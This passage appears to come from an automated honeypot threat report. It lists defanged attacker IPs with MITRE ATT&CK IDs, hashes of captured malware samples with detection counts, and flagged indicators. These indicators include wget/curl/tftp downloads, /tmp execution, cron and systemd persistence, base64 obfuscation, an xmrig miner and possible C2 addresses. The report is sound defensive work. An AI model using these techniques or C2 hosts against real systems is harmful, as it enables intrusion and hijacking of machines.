| `18.97.26[.]69` | 1 | 2026-12-06 16:09 | 2026-12-06 16:09 | 5s | 0 | `T1592` | 🟢 LOW |
| `18.97.5[.]111` | 1 | 2026-12-06 12:57 | 2026-12-06 12:57 | 4s | 0 | `T1592` | 🟢 LOW |
| `18.97.5[.]119` | 1 | 2026-12-06 06:01 | 2026-12-06 06:01 | 0s | 0 | `T1592` | 🟢 LOW |
| `18.97.5[.]29` | 1 | 2026-12-06 08:44 | 2026-12-06 08:44 | 0s | 0 | `T1592` | 🟢 LOW |
| `180.163.67[.]45` | 1 | 2026-12-06 09:51 | 2026-12-06 09:51 | 1s | 0 | `T1592` | 🟢 LOW |
| `180.93.245[.]203` | 1 | 2026-12-06 12:01 | 2026-12-06 12:01 | 1s | 0 | `T1592` | 🟢 LOW |
| `181.79.91[.]180` | 1 | 2026-12-06 10:31 | 2026-12-06 10:31 | 0s | 0 | `T1592` | 🟢 LOW |
| `183.106.20[.]121` | 1 | 2026-12-06 03:09 | 2026-12-06 03:10 | 13s | 0 | `T1592` | 🟢 LOW |
| `183.107.21[.]105` | 1 | 2026-12-06 07:11 | 2026-12-06 07:12 | 26s | 0 | `T1592` | 🟢 LOW |
| `186.128.222[.]98` | 1 | 2026-12-06 05:56 | 2026-12-06 05:56 | 0s | 0 | `T1592` | 🟢 LOW |
| `187.94.255[.]213` | 1 | 2026-12-06 14:23 | 2026-12-06 14:23 | 0s | 0 | `T1592` | 🟢 LOW |
| `190.211.166[.]45` | 1 | 2026-12-06 10:53 | 2026-12-06 10:53 | 0s | 0 | `T1592` | 🟢 LOW |
| `193.47.62[.]148` | 1 | 2026-12-06 05:01 | 2026-12-06 05:01 | 2s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `195.8.40[.]214` | 1 | 2026-12-06 17:54 | 2026-12-06 17:54 | 0s | 0 | `T1592` | 🟢 LOW |
| `195.96.139[.]181` | 1 | 2026-12-06 05:39 | 2026-12-06 05:39 | 0s | 0 | `T1592` | 🟢 LOW |
| `195.96.139[.]75` | 1 | 2026-12-06 11:55 | 2026-12-06 11:55 | 2s | 0 | `T1592` | 🟢 LOW |
| `199.165.159[.]9` | 1 | 2026-12-06 12:02 | 2026-12-06 12:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `20.243.208[.]191` | 1 | 2026-12-06 13:04 | 2026-12-06 13:04 | 0s | 0 | `T1592` | 🟢 LOW |
| `20.29.42[.]53` | 1 | 2026-12-06 04:52 | 2026-12-06 04:52 | 9s | 0 | `T1592` | 🟢 LOW |
| `20.51.235[.]178` | 1 | 2026-12-06 11:22 | 2026-12-06 11:22 | 10s | 0 | `T1592` | 🟢 LOW |
| `200.174.115[.]18` | 1 | 2026-12-06 15:55 | 2026-12-06 15:55 | 0s | 0 | `T1592` | 🟢 LOW |
| `200.90.8[.]86` | 1 | 2026-12-06 14:35 | 2026-12-06 14:35 | 0s | 0 | `T1592` | 🟢 LOW |
| `208.98.50[.]195` | 1 | 2026-12-06 12:28 | 2026-12-06 12:28 | 0s | 0 | `T1592` | 🟢 LOW |
| `213.230.92[.]167` | 1 | 2026-12-06 14:32 | 2026-12-06 14:32 | 0s | 0 | `T1592` | 🟢 LOW |
| `216.226.76[.]20` | 1 | 2026-12-06 03:29 | 2026-12-06 03:29 | 14s | 0 | `T1592` | 🟢 LOW |
| `218.207.6[.]90` | 1 | 2026-12-06 06:10 | 2026-12-06 06:10 | 0s | 0 | `T1592` | 🟢 LOW |
| `222.110.147[.]56` | 1 | 2026-12-06 18:00 | 2026-12-06 18:00 | 0s | 0 | `T1592` | 🟢 LOW |
| `27.130.103[.]97` | 1 | 2026-12-06 09:10 | 2026-12-06 09:10 | 0s | 0 | `T1592` | 🟢 LOW |
| `3.129.187[.]38` | 1 | 2026-12-06 04:25 | 2026-12-06 04:25 | 0s | 0 | `T1592` | 🟢 LOW |
| `31.220.0[.]26` | 1 | 2026-12-06 09:13 | 2026-12-06 09:14 | 63s | 0 | `T1592` | 🟢 LOW |
| `31.220.0[.]26` | 1 | 2026-12-06 14:46 | 2026-12-06 14:47 | 60s | 0 | `T1592` | 🟢 LOW |
| `35.206.135[.]88` | 1 | 2026-12-06 03:47 | 2026-12-06 03:47 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.153[.]60` | 1 | 2026-12-06 04:28 | 2026-12-06 04:28 | 3s | 0 | `T1592` | 🟢 LOW |
| `35.210.216[.]137` | 1 | 2026-12-06 04:23 | 2026-12-06 04:23 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.237[.]56` | 1 | 2026-12-06 04:09 | 2026-12-06 04:09 | 3s | 0 | `T1592` | 🟢 LOW |
| `35.210.252[.]214` | 1 | 2026-12-06 04:01 | 2026-12-06 04:01 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.47[.]104` | 1 | 2026-12-06 05:09 | 2026-12-06 05:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.221.138[.]107` | 1 | 2026-12-06 15:46 | 2026-12-06 15:46 | 0s | 0 | `T1592` | 🟢 LOW |
| `39.109.114[.]248` | 1 | 2026-12-06 10:07 | 2026-12-06 10:07 | 0s | 0 | `T1592` | 🟢 LOW |
| `43.134.184[.]115` | 1 | 2026-12-06 09:58 | 2026-12-06 09:58 | 0s | 0 | `T1592` | 🟢 LOW |
| `43.167.195[.]142` | 1 | 2026-12-06 04:31 | 2026-12-06 04:31 | 0s | 0 | `T1592` | 🟢 LOW |
| `44.220.185[.]130` | 1 | 2026-12-06 13:57 | 2026-12-06 13:57 | 5s | 0 | `T1592` | 🟢 LOW |
| `44.220.185[.]180` | 1 | 2026-12-06 14:53 | 2026-12-06 14:53 | 0s | 0 | `T1592` | 🟢 LOW |
| `44.220.185[.]183` | 1 | 2026-12-06 16:01 | 2026-12-06 16:01 | 0s | 0 | `T1592` | 🟢 LOW |
| `44.220.185[.]84` | 1 | 2026-12-06 09:09 | 2026-12-06 09:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `44.220.188[.]126` | 1 | 2026-12-06 15:58 | 2026-12-06 15:58 | 0s | 0 | `T1592` | 🟢 LOW |
| `44.220.188[.]135` | 1 | 2026-12-06 17:19 | 2026-12-06 17:19 | 5s | 0 | `T1592` | 🟢 LOW |
| `44.220.188[.]172` | 1 | 2026-12-06 15:08 | 2026-12-06 15:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `44.220.188[.]190` | 1 | 2026-12-06 17:41 | 2026-12-06 17:41 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.148.10[.]61` | 1 | 2026-12-06 06:42 | 2026-12-06 06:42 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.148.10[.]61` | 1 | 2026-12-06 09:53 | 2026-12-06 09:53 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.148.10[.]61` | 1 | 2026-12-06 14:09 | 2026-12-06 14:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.156.129[.]70` | 1 | 2026-12-06 18:16 | 2026-12-06 18:16 | 4s | 0 | `T1592` | 🟢 LOW |
| `45.156.129[.]71` | 1 | 2026-12-06 18:16 | 2026-12-06 18:16 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.156.129[.]73` | 1 | 2026-12-06 18:16 | 2026-12-06 18:16 | 8s | 0 | `T1592` | 🟢 LOW |
| `45.170.102[.]118` | 1 | 2026-12-06 17:13 | 2026-12-06 17:13 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.198.224[.]75` | 1 | 2026-12-06 05:13 | 2026-12-06 05:13 | 0s | 0 | `T1592` | 🟢 LOW |
| `46.109.32[.]249` | 1 | 2026-12-06 07:48 | 2026-12-06 07:48 | 20s | 0 | `T1592` | 🟢 LOW |
| `46.109.32[.]249` | 1 | 2026-12-06 10:18 | 2026-12-06 10:19 | 15s | 0 | `T1592` | 🟢 LOW |
| `49.229.72[.]68` | 1 | 2026-12-06 08:59 | 2026-12-06 08:59 | 0s | 0 | `T1592` | 🟢 LOW |
| `49.247.214[.]126` | 1 | 2026-12-06 07:43 | 2026-12-06 07:43 | 1s | 0 | `T1592` | 🟢 LOW |
| `49.37.214[.]53` | 1 | 2026-12-06 16:39 | 2026-12-06 16:39 | 1s | 0 | `T1592` | 🟢 LOW |
| `49.64.85[.]138` | 1 | 2026-12-06 08:43 | 2026-12-06 08:45 | 120s | 0 | `T1592` | 🟢 LOW |
| `50.6.206[.]232` | 1 | 2026-12-06 14:16 | 2026-12-06 14:16 | 0s | 0 | `T1592` | 🟢 LOW |
| `51.254.103[.]32` | 1 | 2026-12-06 09:28 | 2026-12-06 09:28 | 0s | 0 | `T1592` | 🟢 LOW |
| `51.254.103[.]32` | 1 | 2026-12-06 15:45 | 2026-12-06 15:45 | 0s | 0 | `T1592` | 🟢 LOW |
| `54.173.117[.]64` | 1 | 2026-12-06 03:39 | 2026-12-06 03:39 | 3s | 0 | `T1592` | 🟢 LOW |
| `60.240.45[.]24` | 1 | 2026-12-06 05:41 | 2026-12-06 05:41 | 0s | 0 | `T1592` | 🟢 LOW |
| `61.156.89[.]227` | 1 | 2026-12-06 12:57 | 2026-12-06 12:57 | 0s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]17` | 1 | 2026-12-06 04:18 | 2026-12-06 04:18 | 2s | 0 | `T1592` | 🟢 LOW |
| `66.116.252[.]157` | 1 | 2026-12-06 08:10 | 2026-12-06 08:10 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.116.253[.]148` | 1 | 2026-12-06 04:05 | 2026-12-06 04:05 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]101` | 1 | 2026-12-06 08:32 | 2026-12-06 08:32 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]198` | 1 | 2026-12-06 12:27 | 2026-12-06 12:27 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]109` | 1 | 2026-12-06 09:07 | 2026-12-06 09:07 | 14s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]81` | 1 | 2026-12-06 14:31 | 2026-12-06 14:31 | 3s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]91` | 1 | 2026-12-06 04:31 | 2026-12-06 04:31 | 2s | 0 | `T1592` | 🟢 LOW |
| `73.42.27[.]241` | 1 | 2026-12-06 04:26 | 2026-12-06 04:26 | 0s | 0 | `T1592` | 🟢 LOW |
| `73.74.206[.]93` | 1 | 2026-12-06 08:24 | 2026-12-06 08:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | 1 | 2026-12-06 13:59 | 2026-12-06 13:59 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]130` | 1 | 2026-12-06 04:32 | 2026-12-06 04:32 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]130` | 1 | 2026-12-06 08:37 | 2026-12-06 08:37 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]132` | 1 | 2026-12-06 14:44 | 2026-12-06 14:44 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.90.185[.]14` | 1 | 2026-12-06 04:40 | 2026-12-06 04:40 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.92.253[.]154` | 1 | 2026-12-06 18:12 | 2026-12-06 18:12 | 0s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-12-06 06:19 | 2026-12-06 06:19 | 6s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-12-06 10:33 | 2026-12-06 10:33 | 6s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-12-06 14:42 | 2026-12-06 14:42 | 6s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-12-06 18:54 | 2026-12-06 18:54 | 6s | 0 | `T1592` | 🟢 LOW |
| `79.108.220[.]136` | 1 | 2026-12-06 14:17 | 2026-12-06 14:17 | 0s | 0 | `T1592` | 🟢 LOW |
| `8.141.12[.]219` | 1 | 2026-12-06 18:38 | 2026-12-06 18:38 | 2s | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]234` | 1 | 2026-12-06 17:38 | 2026-12-06 17:38 | 9s | 0 | `T1592` | 🟢 LOW |
| `83.168.110[.]147` | 1 | 2026-12-06 11:50 | 2026-12-06 11:50 | 0s | 0 | `T1592` | 🟢 LOW |
| `83.168.71[.]124` | 1 | 2026-12-06 14:20 | 2026-12-06 14:20 | 0s | 0 | `T1592` | 🟢 LOW |
| `84.54.72[.]33` | 1 | 2026-12-06 07:21 | 2026-12-06 07:21 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.217.149[.]65` | 1 | 2026-12-06 11:24 | 2026-12-06 11:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `86.54.31[.]32` | 1 | 2026-12-06 09:39 | 2026-12-06 09:39 | 0s | 0 | `T1592` | 🟢 LOW |
| `87.106.87[.]87` | 1 | 2026-12-06 14:15 | 2026-12-06 14:15 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]50` | 1 | 2026-12-06 05:17 | 2026-12-06 05:17 | 8s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `92.118.39[.]50` | 1 | 2026-12-06 10:26 | 2026-12-06 10:27 | 10s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]63` | 1 | 2026-12-06 14:46 | 2026-12-06 14:46 | 9s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `92.118.39[.]78` | 1 | 2026-12-06 17:04 | 2026-12-06 17:04 | 7s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `92.51.2[.]85` | 1 | 2026-12-06 08:29 | 2026-12-06 08:29 | 0s | 0 | `T1592` | 🟢 LOW |
| `95.90.13[.]168` | 1 | 2026-12-06 15:46 | 2026-12-06 15:46 | 0s | 0 | `T1592` | 🟢 LOW |
| `98.80.4[.]126` | 1 | 2026-12-06 17:21 | 2026-12-06 17:21 | 0s | 0 | `T1592` | 🟢 LOW |
| `98.80.4[.]65` | 1 | 2026-12-06 09:33 | 2026-12-06 09:33 | 0s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
| `0db4656687a425c47d19000db866db52c7e415dbfaf6b5c651adcb9275ab23ca` | Unknown binary | `0db4656687a425c4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0dc95fb4077cce0bff19aa1a77109d059dff6503bbf6c1b0dd2f41fc0a4c88e7` | Unknown binary | `0dc95fb4077cce0b...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0de787cffbec4dcc42e0ecd9491795c7dfe8fe4a955cb67a87544d5c36070982` | ELF Binary (Linux executable) (x86-64 64-bit) | `0de787cffbec4dcc...` | 43/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` | Bash Script | `0fad00ddec16b67f...` | 70/100 | 🔴 HIGH | **25/75** 🔴 |
| `107a9bfb3d0bb71a33ae17a9eac844a7a7562270a09b5ccce608a78316df0222` | ELF Binary (Linux executable) (x86 32-bit) | `107a9bfb3d0bb71a...` | 35/100 | 🟢 LOW | **13/75** 🔴 |
| `11707e3902992c8e20e19de09cbc78381e43234c4560a706a031fe01ce7e96fb` | ELF Binary (Linux executable) (x86-64 64-bit) | `11707e3902992c8e...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `12de77bef9500e41c76a2200bc6fa712e7e3fc188dfdd92a764a22c3421b7208` | ELF Binary (Linux executable) (x86-64 64-bit) | `12de77bef9500e41...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `13960b7e69159907f67f84ce6398d29f73686602ef2c36d837237288f4fe8785` | Bash Script | `13960b7e69159907...` | 58/100 | 🟡 MEDIUM | **20/75** 🔴 |
| `155f0ec763ff3db0f48796e55d1401620dd739d66ab88a8dd78d8fae18cfc79f` | Shell Script | `155f0ec763ff3db0...` | 56/100 | 🟡 MEDIUM | **15/75** 🔴 |
| `16254f69dc7011bdd51beb489af5e9825959e4098e565332da99f8cb58b7a76e` | ELF Binary (Linux executable) (x86 32-bit) | `16254f69dc7011bd...` | 30/100 | 🟢 LOW | **1/75** 🔴 |
| `163cb287fd8f81c13901eb4ddaea2db326213f4d2095e0e64321b9afd8300480` | ELF Binary (Linux executable) (x86 32-bit) | `163cb287fd8f81c1...` | 36/100 | 🟢 LOW | **15/75** 🔴 |
| `16d3440fcc067823afc44dcbccea9fbbc2f8c68ae53b7aea45f9adff4c127086` | Bash Script | `16d3440fcc067823...` | 65/100 | 🟡 MEDIUM | **14/72** 🔴 |
| `183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` | Bash Script | `183fb8e38eeb1160...` | 83/100 | 🔴 HIGH | **31/70** 🔴 |
| `1858c51b58e913ca8d868ea94493ad1c74fad15ce283d94c10c22ceb3e92541d` | ELF Binary (Linux executable) (AArch64 64-bit) | `1858c51b58e913ca...` | 42/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `187b67e5e2116293144f4009b1f224ed09eea924dd4ade00741a66792a63b45a` | ELF Binary (Linux executable) (x86-64 64-bit) | `187b67e5e2116293...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` | ELF Binary (Linux executable) (MIPS 32-bit) | `1913ed2ad175632b...` | 86/100 | 🔴 HIGH | **42/75** 🔴 |
| `1946ee7ec655de32199ce87390699db1e18d80438bdf01f3b813a929e5cce4e6` | ELF Binary (Linux executable) (MIPS 32-bit) | `1946ee7ec655de32...` | 58/100 | 🟡 MEDIUM | **45/75** 🔴 |
| `197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` | Bash Script | `197c74408e15bd11...` | 70/100 | 🔴 HIGH | **27/75** 🔴 |
| `19e78c00d07f011fcb708ffb12f8dd2fd0f1e57faaf21129b53c7f68ae611e60` | ELF Binary (Linux executable) (x86-64 64-bit) | `19e78c00d07f011f...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `1b3d42e9c13d4d3c0ac6b6aa1584d060b3bc354936be815e12c9a243a470c7f3` | Shell Script | `1b3d42e9c13d4d3c...` | 52/100 | 🟡 MEDIUM | **5/74** 🔴 |
| `1bc1c784057dc4e36fcc913fe03b1f0cae8474063b486ae3443b9ef8bced9548` | Bash Script | `1bc1c784057dc4e3...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `1bd3745a4f9043ead807d7777669b0dbf5b56985e5b3dd9d7cff8384154ea4a8` | ELF Binary (Linux executable) (x86-64 64-bit) | `1bd3745a4f9043ea...` | 45/100 | 🟡 MEDIUM | **40/76** 🔴 |
| `1c847d3bd3ef4bf7e21a7091f1479e0e2ca432585ebea996653845b9adfb150e` | ELF Binary (Linux executable) (x86-64 64-bit) | `1c847d3bd3ef4bf7...` | 46/100 | 🟡 MEDIUM | **40/75** 🔴 |
| `1d64be0ba1bd9924c3e29ae460db9407e4e33afeb864c9e39377ae4a87fa09db` | Shell Script | `1d64be0ba1bd9924...` | 72/100 | 🔴 HIGH | **7/75** 🔴 |
| `1e5e56d2ffc990b1dd966e12a02d89d7dcad92c2f23c34834fbfa8c792d56520` | Unknown binary | `1e5e56d2ffc990b1...` | 22/100 | 🟢 LOW | **30/75** 🔴 |
| `1e70b63472772e3f5092ffe9c3573470e73590e6ab6d93fdcede1d368a5fd72d` | Bash Script | `1e70b63472772e3f...` | 60/100 | 🟡 MEDIUM | **27/75** 🔴 |

**Suspicious Indicators — HIGH Severity Samples:**

_`0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` (0583d9e18684b6297a1219d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Hardware recon` — `cat /proc/cpuinfo`

_`05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` (05af569c3595b01e0724bc96...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/.kworker`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` (07c0a0af63dde8dc2e36dc58...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.160[.]222:55487`

_`09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` (09591253a95411d60c2b0d53...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `Execution from /tmp` — `/tmp/condi`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`

_`0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` (0fad00ddec16b67f3131aa4e...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`

_`183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` (183fb8e38eeb1160f392f6d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `chmod +x (make executable)` — `chmod +x`

_`1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` (1913ed2ad175632b1b75e99b...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`
- `Crypto miner binary` — `xmrig`

_`197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` (197c74408e15bd1168105f56...)_
- `Execution from /tmp` — `/tmp/clean_file`
- `Base64 decode (obfuscation)` — `base64 -d`
- `Cron persistence` — `crontab`

_`1d64be0ba1bd9924c3e29ae460db9407e4e33afeb864c9e39377ae4a87fa09db` (1d64be0ba1bd9924c3e29ae4...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Hardware recon` — `cat /proc/cpuinfo`
- `IP:Port (possible C2)` — `198.144.179[.]82:80`

---

## 🌐 Top Attacker IPs by Abuse Score

| IP | Country | ISP | Abuse Score | OTX Pulses |
|---|---|---|---|---|
| `80.94.95[.]118` | RO | UNMANAGED LTD | **100** ⚠️ | 0 |
| `137.184.169[.]96` | CA | DigitalOcean, LLC | **100** ⚠️ | 10 |
| `186.96.158[.]180` | MX | TOTAL PLAY TELECOMUNICACIONES, S.A.P.I. DE C.V. | **100** ⚠️ | 50 |
| `70.32.86[.]195` | US | GoDaddy.com, LLC | **100** ⚠️ | 50 |
| `46.109.32[.]249` | LV | SIA Tet | **100** ⚠️ | 42 |
| `218.207.6[.]90` | CN | China Mobile Communications Corporation - chongqing | **100** ⚠️ | 6 |
| `116.49.244[.]155` | HK | Hong Kong Telecommunications (HKT) Limited Mass Internet | **100** ⚠️ | 17 |
| `195.8.40[.]214` | UA | Anton Tytiuk | **100** ⚠️ | 3 |
| `87.106.87[.]87` | DE | IONOS SE | **100** ⚠️ | 35 |
| `151.243.11[.]143` | NL | LLC VASH KREDIT BANK | **100** ⚠️ | 50 |

---

## 🎯 Top TTPs Observed (MITRE ATT&CK)

| TTP ID | Count |
|---|---|
| [T1592](https://attack.mitre.org/techniques/T1592) | 197 |
| [T1078](https://attack.mitre.org/techniques/T1078) | 165 |
| [T1059.004](https://attack.mitre.org/techniques/T1059/004) | 17 |
| [T1021.004](https://attack.mitre.org/techniques/T1021/004) | 9 |
| [T1105](https://attack.mitre.org/techniques/T1105) | 8 |

---

## 🔕 False Positive Summary (58 filtered)

| Reason | Count |
|---|---|
| AbuseIPDB score 0 below threshold 25 | 15 |
| AbuseIPDB score 12 below threshold 25 | 1 |
| AbuseIPDB score 14 below threshold 25 | 1 |
| AbuseIPDB score 15 below threshold 25 | 1 |
| AbuseIPDB score 17 below threshold 25 | 2 |
| AbuseIPDB score 19 below threshold 25 | 3 |
| AbuseIPDB score 2 below threshold 25 | 4 |
| AbuseIPDB score 21 below threshold 25 | 1 |
| AbuseIPDB score 22 below threshold 25 | 2 |
| AbuseIPDB score 23 below threshold 25 | 1 |
| AbuseIPDB score 24 below threshold 25 | 6 |
| AbuseIPDB score 3 below threshold 25 | 1 |
| AbuseIPDB score 5 below threshold 25 | 2 |
